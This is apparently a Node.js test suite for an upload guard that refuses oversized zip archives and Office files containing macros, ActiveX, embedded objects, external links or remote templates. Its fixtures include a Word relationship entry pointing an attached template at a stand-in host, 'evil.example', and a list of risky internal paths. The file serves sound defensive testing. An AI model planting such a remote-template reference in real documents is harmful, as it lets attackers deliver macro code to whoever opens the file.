// zipGuard: a zip that declares too many parts or too much data is refused before it is opened.
const test = require("node:test");
const assert = require("node:assert/strict");
const zlib = require("zlib");

const { assertZipIsReasonable } = require("../src/lib/zipGuard");

// A minimal zip directory: one stored entry per name, declared uncompressed size = `size`.
function fakeZip(entries) {
  const central = [];
  for (const { name, size } of entries) {
    const head = Buffer.alloc(46);
    head.writeUInt32LE(0x02014b50, 0);
    head.writeUInt32LE(size, 24);
    head.writeUInt16LE(Buffer.byteLength(name), 28);
    central.push(Buffer.concat([head, Buffer.from(name)]));
  }
  const dir = Buffer.concat(central);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(dir.length, 12);
  eocd.writeUInt32LE(0, 16);
  return Buffer.concat([dir, eocd]);
}

test("a normal zip passes", () => {
  assert.doesNotThrow(() => assertZipIsReasonable(fakeZip([{ name: "xl/workbook.xml", size: 2000 }, { name: "xl/sheet1.xml", size: 400000 }])));
});

test("a zip that declares too much data is refused", () => {
  assert.throws(() => assertZipIsReasonable(fakeZip([{ name: "a.xml", size: 40 * 1024 * 1024 }, { name: "b.xml", size: 40 * 1024 * 1024 }])), /too large once opened/);
});

test("a zip with too many parts is refused", () => {
  const many = Array.from({ length: 2001 }, (_, i) => ({ name: `f${i}.xml`, size: 1 }));
  assert.throws(() => assertZipIsReasonable(fakeZip(many)), /too many parts/);
});

test("something that is not a zip is left to the real reader", () => {
  assert.doesNotThrow(() => assertZipIsReasonable(Buffer.from("not a zip at all, just text")));
  assert.doesNotThrow(() => assertZipIsReasonable(zlib.deflateSync(Buffer.from("x"))));
});

// ---- active content (macros, embedded objects, remote templates) ----

const {
  assertNoActiveContent,
  listZipEntries,
  readZipEntry,
  ACTIVE_CONTENT_MESSAGE,
} = require("../src/lib/zipGuard");
const { docxToText } = require("../src/lib/contractExtract");

// A real zip with several deflated entries: [{ name, content }].
function zipOf(files) {
  const locals = [];
  const centrals = [];
  let offset = 0;
  for (const { name, content } of files) {
    const data = Buffer.from(content, "utf8");
    const packed = zlib.deflateRawSync(data);
    const nameBuf = Buffer.from(name);
    const crc = zlib.crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(8, 8);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(packed.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(nameBuf.length, 26);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(8, 10);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(packed.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(nameBuf.length, 28);
    central.writeUInt32LE(offset, 42);
    const localPart = Buffer.concat([local, nameBuf, packed]);
    locals.push(localPart);
    centrals.push(Buffer.concat([central, nameBuf]));
    offset += localPart.length;
  }
  const dir = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(files.length, 8);
  eocd.writeUInt16LE(files.length, 10);
  eocd.writeUInt32LE(dir.length, 12);
  eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, dir, eocd]);
}

const BODY = '<w:document><w:body><w:p><w:r><w:t>Contract text</w:t></w:r></w:p></w:body></w:document>';
const REL_LOCAL = '<Relationships><Relationship Id="rId1" Type="http://x/styles" Target="styles.xml"/></Relationships>';
const REL_REMOTE =
  '<Relationships><Relationship Id="rId1" Type="http://x/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>';

test("listZipEntries gives the names, and [] for a non-zip", () => {
  const names = listZipEntries(zipOf([{ name: "word/document.xml", content: BODY }, { name: "[Content_Types].xml", content: "<a/>" }]));
  assert.deepEqual(names, ["word/document.xml", "[Content_Types].xml"]);
  assert.deepEqual(listZipEntries(Buffer.from("plain text")), []);
});

test("a macro project, ActiveX, embedded objects or external links are refused", () => {
  for (const name of [
    "word/vbaProject.bin",
    "xl/vbaProject.bin",
    "word/activeX/activeX1.xml",
    "word/embeddings/oleObject1.bin",
    "xl/embeddings/Microsoft_Excel_Sheet1.xlsx",
    "xl/externalLinks/externalLink1.xml",
  ]) {
    const file = zipOf([{ name: "word/document.xml", content: BODY }, { name, content: "x" }]);
    assert.throws(() => assertNoActiveContent(file), (err) => err.status === 400 && err.message === ACTIVE_CONTENT_MESSAGE, name);
  }
});

test("a remote attached template is refused, a local one is not", () => {
  const remote = zipOf([{ name: "word/document.xml", content: BODY }, { name: "word/_rels/settings.xml.rels", content: REL_REMOTE }]);
  assert.throws(() => assertNoActiveContent(remote), (err) => err.status === 400 && err.message === ACTIVE_CONTENT_MESSAGE);
  const local = zipOf([{ name: "word/document.xml", content: BODY }, { name: "word/_rels/settings.xml.rels", content: REL_LOCAL }]);
  assert.doesNotThrow(() => assertNoActiveContent(local));
});

test("a plain document still passes and is read", () => {
  const plain = zipOf([
    { name: "[Content_Types].xml", content: "<Types/>" },
    { name: "word/document.xml", content: BODY },
    { name: "word/_rels/settings.xml.rels", content: REL_LOCAL },
  ]);
  assert.doesNotThrow(() => assertNoActiveContent(plain));
  assert.match(docxToText(plain), /Contract text/);
  assert.equal(readZipEntry(plain, "word/document.xml").toString(), BODY);
});

test("docxToText refuses a macro file renamed to .docx", () => {
  const macro = zipOf([{ name: "word/document.xml", content: BODY }, { name: "word/vbaProject.bin", content: "x" }]);
  assert.throws(() => docxToText(macro), /macros or other files hidden inside/);
});

test("a non-zip is left to the real reader", () => {
  assert.doesNotThrow(() => assertNoActiveContent(Buffer.from("not a zip")));
});

test("the BOM import refuses an .xlsm renamed to .xlsx before opening it", async () => {
  const { parseBomWorkbook } = require("../src/lib/bomImport");
  const macro = zipOf([{ name: "xl/workbook.xml", content: "<workbook/>" }, { name: "xl/vbaProject.bin", content: "x" }]);
  await assert.rejects(() => parseBomWorkbook(macro), (err) => err.status === 400 && err.message === ACTIVE_CONTENT_MESSAGE);
});
